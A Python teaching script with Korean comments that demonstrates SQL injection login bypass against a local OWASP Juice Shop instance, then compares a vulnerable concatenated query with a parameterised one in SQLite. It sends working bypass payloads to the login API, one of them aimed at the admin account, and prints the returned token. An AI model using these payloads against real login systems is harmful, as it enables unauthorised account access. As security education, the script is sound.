#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
sqli_demo.py — OWASP Juice Shop SQL Injection 데모 (로그인 인증 우회)

[목적]
  - SQL Injection을 통한 로그인 인증 우회(Authentication Bypass) 시연
  - 취약한 쿼리(문자열 연결) vs 안전한 쿼리(Prepared Statement) 비교로 방어 기법 설명

[주의]
  - 교육용입니다. 반드시 '본인이 직접 구축한' Juice Shop 환경에서만 실행하세요.
  - 공용/타인 서버 대상 실행은 하지 마세요.

[실행 환경]
  - Juice Shop을 로컬에 띄운 상태(기본 http://localhost:3000)
  - 대상 변경: 환경변수 JUICE_URL 또는 실행 인자로 지정
      예) JUICE_URL=http://localhost:3000 python3 sqli_demo.py
          python3 sqli_demo.py http://localhost:3000
"""

import os
import sys
import json

try:
    import requests
except ImportError:
    print("[!] requests 모듈이 필요합니다:  pip install requests")
    sys.exit(1)


# ----------------------------------------------------------------------
# 설정
# ----------------------------------------------------------------------
TARGET = (sys.argv[1] if len(sys.argv) > 1 else os.environ.get("JUICE_URL", "http://localhost:3000")).rstrip("/")
LOGIN_ENDPOINT = "/rest/user/login"   # Juice Shop 로그인 API


def line(title=""):
    print("\n" + "=" * 70)
    if title:
        print(title)
        print("=" * 70)


def try_login(email, password, label):
    """로그인 요청을 보내고 요청/응답을 요약 출력한다."""
    url = TARGET + LOGIN_ENDPOINT
    body = {"email": email, "password": password}

    print(f"\n[{label}]")
    print(f"  요청 URL   : POST {url}")
    print(f"  요청 Body  : {json.dumps(body, ensure_ascii=False)}")

    try:
        r = requests.post(url, json=body, timeout=10)
    except requests.exceptions.RequestException as e:
        print(f"  [!] 연결 실패: {e}")
        print(f"  [!] Juice Shop이 {TARGET} 에서 실행 중인지 확인하세요.")
        return None

    print(f"  응답 상태  : {r.status_code}")

    # 성공 시 인증 토큰(JWT)이 반환됨
    if r.status_code == 200:
        try:
            auth = r.json().get("authentication", {})
            token = auth.get("token", "")
            umail = auth.get("umail", "(unknown)")
            print(f"  >> 로그인 성공! 계정: {umail}")
            print(f"  >> 발급된 JWT(앞 40자): {token[:40]}...")
        except Exception:
            print(f"  >> 응답(raw): {r.text[:200]}")
        return r
    else:
        snippet = r.text[:120].replace("\n", " ")
        print(f"  >> 로그인 실패. 응답: {snippet}")
        return r


def attack_demo():
    line("[1] 공격 시연 — SQL Injection 로그인 인증 우회")
    print("""
  Juice Shop의 로그인은 내부적으로 아래와 유사한 쿼리를 실행합니다(취약):
      SELECT * FROM Users
      WHERE email = '<입력된_이메일>' AND password = '<해시된_비밀번호>'

  이메일 입력값에 ' OR 1=1-- 를 넣으면 쿼리 구조가 바뀌어
  비밀번호 조건이 주석(--) 처리되고, 조건이 항상 참(1=1)이 되어
  첫 번째 사용자(관리자)로 로그인됩니다.
""")

    # (a) 정상 실패 케이스 — 비교군
    try_login("not-a-user@test.com", "wrongpassword",
              "정상 로그인 시도(존재하지 않는 계정) — 실패 예상")

    # (b) 인증 우회 — 임의의 첫 사용자로 로그인
    try_login("' OR 1=1--", "anything",
              "SQLi 인젝션: 아무 사용자(보통 admin)로 우회")

    # (c) 특정 계정 지정 우회 — 관리자 계정 타겟팅
    try_login("admin@juice-sh.op'--", "anything",
              "SQLi 인젝션: admin 계정 지정 우회")


def defense_demo():
    """
    서버 없이 동작하는 방어 데모.
    동일한 악성 입력을 (1) 취약한 문자열 연결 쿼리와
    (2) 안전한 파라미터 바인딩(Prepared Statement)에 각각 넣어 결과를 비교한다.
    """
    import sqlite3

    line("[2] 방어 데모 — Prepared Statement(파라미터 바인딩)")

    conn = sqlite3.connect(":memory:")
    cur = conn.cursor()
    cur.execute("CREATE TABLE Users (id INTEGER, email TEXT, password TEXT)")
    cur.execute("INSERT INTO Users VALUES (1, 'admin@juice-sh.op', 'hash_admin')")
    cur.execute("INSERT INTO Users VALUES (2, 'user@juice-sh.op', 'hash_user')")
    conn.commit()

    evil_email = "' OR 1=1--"
    evil_pw = "anything"
    print(f"\n  동일한 악성 입력 사용 →  email = {evil_email!r},  password = {evil_pw!r}")

    # (1) 취약한 방식: 입력값을 쿼리 문자열에 직접 연결
    vulnerable_sql = (
        "SELECT id, email FROM Users "
        f"WHERE email = '{evil_email}' AND password = '{evil_pw}'"
    )
    print("\n  [취약] 문자열 연결 쿼리:")
    print(f"      {vulnerable_sql}")
    rows = cur.execute(vulnerable_sql).fetchall()
    if rows:
        print(f"      >> 결과: {rows}  → ⚠ 인증 우회 성공(공격 성립)")
    else:
        print("      >> 결과 없음")

    # (2) 안전한 방식: ? 플레이스홀더로 값 바인딩 → 입력은 '데이터'로만 취급
    safe_sql = "SELECT id, email FROM Users WHERE email = ? AND password = ?"
    print("\n  [안전] Prepared Statement(파라미터 바인딩):")
    print(f"      {safe_sql}   ← 값: ({evil_email!r}, {evil_pw!r})")
    rows = cur.execute(safe_sql, (evil_email, evil_pw)).fetchall()
    if rows:
        print(f"      >> 결과: {rows}")
    else:
        print("      >> 결과 없음  → ✅ 공격 차단(입력이 SQL 구문이 아닌 문자열 값으로 처리됨)")

    conn.close()

    print("""
  [핵심]
    - 취약: 사용자 입력이 SQL '구문'의 일부가 되어 쿼리 논리가 변조됨.
    - 방어: 파라미터 바인딩은 입력을 항상 '데이터 값'으로만 취급 → 구문 변조 불가.
    - 추가 방어: 최소 권한 DB 계정, 입력 검증/허용목록, ORM 사용, 에러 메시지 숨김.
""")


def main():
    print("#" * 70)
    print("# OWASP Juice Shop — SQL Injection 데모 (로그인 인증 우회)")
    print(f"# 대상: {TARGET}")
    print("#" * 70)
    attack_demo()
    defense_demo()
    line("데모 종료")


if __name__ == "__main__":
    main()
